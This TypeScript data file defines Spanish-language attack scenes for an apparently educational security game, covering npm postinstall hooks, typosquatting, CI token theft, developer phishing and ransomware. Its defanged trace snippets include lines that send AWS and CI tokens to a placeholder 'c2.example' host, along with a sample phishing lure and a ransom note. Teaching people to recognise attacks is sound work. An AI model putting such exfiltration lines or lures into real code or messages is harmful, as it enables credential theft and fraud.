import type { AttackScene } from '../game/types.ts';

/**
 * Attack scenes — pure DATA, one per threat id. Each is a small node network
 * with a payload that travels between nodes. Conceptual only: these illustrate
 * HOW an attack looks, never how to run one. resolveThreat() and the economy
 * are untouched by this layer.
 *
 * Per step:
 *  - `note`  : terse telemetry line for the accumulating trace log (falls back
 *              to `narration`).
 *  - `trace` : optional concrete, DEFANGED snippet (benign real command,
 *              `*.example` placeholder, or sanitised lure with its red flags).
 *              For recognition — never a functional payload or deployable lure.
 *
 * Add a scene: define nodes + steps and map it by threat id below.
 */
export const SCENES: Record<string, AttackScene> = {
  'npm-postinstall': {
    nodes: [
      { id: 'attacker', x: 8, y: 50, icon: 'skull', label: 'Atacante' },
      { id: 'npm', x: 35, y: 18, icon: 'package', label: 'Registro npm' },
      { id: 'team', x: 48, y: 72, icon: 'users', label: 'Tu equipo' },
      { id: 'ci', x: 72, y: 30, icon: 'gear', label: 'Build / CI' },
      { id: 'cloud', x: 90, y: 70, icon: 'cloud', label: 'Nube AWS' },
    ],
    steps: [
      {
        from: 'attacker',
        to: 'npm',
        kind: 'payload',
        narration: 'Una version nueva del paquete trae codigo anadido que corre al instalar.',
        note: 'publica version con script de instalacion oculto',
        trace: {
          label: 'package.json del paquete comprometido',
          lines: ['"scripts": {', '  "postinstall": "node ./setup.js"', '}'],
        },
      },
      {
        from: 'npm',
        to: 'team',
        kind: 'payload',
        narration: 'Actualizas a ciegas: el script de instalacion se ejecuta en tu maquina.',
        note: 'el script se ejecuta en tu host al instalar',
        trace: {
          label: 'shell',
          lines: ['$ npm install', '# postinstall corre setup.js automaticamente'],
        },
        falls: 'team',
      },
      {
        from: 'team',
        to: 'ci',
        kind: 'control',
        narration: 'El mismo paquete se instala en el pipeline de build.',
        note: 'el paquete entra al pipeline de build',
        trace: {
          label: 'shell (runner CI)',
          lines: ['$ npm ci   # mismo lockfile en el runner', '# el hook hereda los permisos del job'],
        },
        falls: 'ci',
      },
      {
        from: 'ci',
        to: 'cloud',
        kind: 'exfil',
        narration: 'Lee variables de entorno y exfiltra los tokens de la nube.',
        note: 'exfiltra tokens de la nube desde el entorno',
        trace: {
          label: 'setup.js (defanged)',
          lines: [
            'fetch("http://c2.example/i", {',
            '  body: env.AWS_SECRET_ACCESS_KEY  // <- exfil',
            '})',
          ],
        },
        falls: 'cloud',
      },
    ],
  },

  typosquat: {
    nodes: [
      { id: 'attacker', x: 8, y: 30, icon: 'skull', label: 'Atacante' },
      { id: 'npm', x: 40, y: 20, icon: 'package', label: 'Paquete impostor' },
      { id: 'dev', x: 45, y: 75, icon: 'users', label: 'Desarrollador' },
      { id: 'app', x: 85, y: 50, icon: 'gear', label: 'Tu aplicacion' },
    ],
    steps: [
      {
        from: 'attacker',
        to: 'npm',
        kind: 'payload',
        narration: 'Publica un paquete con nombre casi identico a uno popular.',
        note: 'registra nombre casi identico al popular',
        trace: {
          label: 'publish',
          lines: ['$ npm publish', '# nombre: "reqeusts"  (real: "requests")'],
        },
      },
      {
        from: 'npm',
        to: 'dev',
        kind: 'payload',
        narration: 'Un error tipografico (o una sugerencia de IA) instala el impostor.',
        note: 'un typo instala el paquete impostor',
        trace: {
          label: 'shell',
          lines: ['$ npm install reqeusts   # <- typo', '# instala el impostor, no el real'],
        },
        falls: 'dev',
      },
      {
        from: 'dev',
        to: 'app',
        kind: 'exfil',
        narration: 'El codigo no confiable entra al arbol de dependencias de produccion.',
        note: 'codigo no confiable llega a produccion',
        trace: {
          label: 'build',
          lines: ['$ npm run build', '# el impostor queda dentro del bundle'],
        },
        falls: 'app',
      },
    ],
  },

  'ci-token-theft': {
    nodes: [
      { id: 'attacker', x: 10, y: 25, icon: 'skull', label: 'Atacante' },
      { id: 'job', x: 40, y: 55, icon: 'gear', label: 'Job de build' },
      { id: 'token', x: 65, y: 25, icon: 'key', label: 'Token estatico' },
      { id: 'cloud', x: 90, y: 60, icon: 'cloud', label: 'Nube AWS' },
    ],
    steps: [
      {
        from: 'attacker',
        to: 'job',
        kind: 'control',
        narration: 'Un paso o accion de terceros corre dentro del job con permisos amplios.',
        note: 'accion de terceros corre en el job',
        trace: {
          label: 'workflow.yml',
          lines: ['- uses: third-party/action@main', '  # corre con los secretos del job'],
        },
      },
      {
        from: 'job',
        to: 'token',
        kind: 'payload',
        narration: 'Captura una credencial de larga vida guardada como secreto.',
        note: 'captura el token de larga vida',
        trace: {
          label: 'env (defanged)',
          lines: ['post("http://c2.example/t",', '     env.CI_DEPLOY_TOKEN)  // <- robo'],
        },
        falls: 'token',
      },
      {
        from: 'token',
        to: 'cloud',
        kind: 'exfil',
        narration: 'Reutiliza el token para leer y desplegar recursos en la nube.',
        note: 'reutiliza el token contra la nube',
        trace: {
          label: 'nota',
          lines: ['# el token estatico no caduca', '# -> reutilizado fuera del pipeline = acceso persistente'],
        },
        falls: 'cloud',
      },
    ],
  },

  'dev-phishing': {
    nodes: [
      { id: 'attacker', x: 8, y: 50, icon: 'skull', label: 'Atacante' },
      { id: 'mail', x: 34, y: 25, icon: 'mail', label: 'Correo señuelo' },
      { id: 'dev', x: 52, y: 72, icon: 'users', label: 'Desarrollador' },
      { id: 'panel', x: 88, y: 45, icon: 'lock', label: 'Panel interno' },
    ],
    steps: [
      {
        from: 'attacker',
        to: 'mail',
        kind: 'payload',
        narration: 'Envia un correo dirigido a una persona con acceso elevado.',
        note: 'correo dirigido a una cuenta con acceso',
        trace: {
          label: 'email — señales de alerta',
          lines: [
            'De: it-support@empresa-falsa.example  (remitente falsificado)',
            'Asunto: [URGENTE] Verifica tu cuenta hoy  (presion/urgencia)',
          ],
        },
      },
      {
        from: 'mail',
        to: 'dev',
        kind: 'control',
        narration: 'El enlace lleva a una pagina que captura la contrasena.',
        note: 'pagina señuelo captura la contrasena',
        trace: {
          label: 'email — el enlace (no hacer clic)',
          lines: [
            'Tu acceso expira en 1h. Entra aqui:',
            'http://login.empresa-falsa.example/sso  (dominio impostor)',
          ],
        },
        falls: 'dev',
      },
      {
        from: 'dev',
        to: 'panel',
        kind: 'exfil',
        narration: 'Reutiliza la contrasena robada para suplantar e iniciar sesion.',
        note: 'reutiliza la contrasena para suplantar',
        trace: {
          label: 'nota',
          lines: ['# sin MFA, la contrasena robada basta', '# inicio de sesion suplantado en el panel'],
        },
        falls: 'panel',
      },
    ],
  },

  ransomware: {
    nodes: [
      { id: 'attacker', x: 8, y: 30, icon: 'skull', label: 'Atacante' },
      { id: 'host', x: 38, y: 60, icon: 'users', label: 'Equipo comprometido' },
      { id: 'data', x: 70, y: 30, icon: 'database', label: 'Almacen de datos' },
      { id: 'leak', x: 90, y: 70, icon: 'cloud', label: 'Sitio de filtracion' },
    ],
    steps: [
      {
        from: 'attacker',
        to: 'host',
        kind: 'control',
        narration: 'Usa un acceso previo (credencial filtrada o equipo comprometido).',
        note: 'entra con un acceso previo',
        trace: {
          label: 'nota',
          lines: ['# punto de entrada: credencial filtrada', '# o equipo ya comprometido'],
        },
      },
      {
        from: 'host',
        to: 'data',
        kind: 'exfil',
        narration: 'Copia los datos y luego los cifra en su lugar.',
        note: 'copia y cifra los datos',
        trace: {
          label: 'nota (conceptual)',
          lines: ['# 1) copia los datos a un destino externo', '# 2) cifra los originales in situ'],
        },
        falls: 'data',
      },
      {
        from: 'data',
        to: 'leak',
        kind: 'exfil',
        narration: 'Doble extorsion: amenaza con publicar lo robado si no pagas.',
        note: 'doble extorsion: amenaza con publicar',
        trace: {
          label: 'nota de rescate (ilustrativa)',
          lines: ['Tus datos estan cifrados y copiados.', 'Paga o se publican en leak.example.'],
        },
        falls: 'leak',
      },
    ],
  },
};

export function sceneFor(threatId: string): AttackScene | undefined {
  return SCENES[threatId];
}
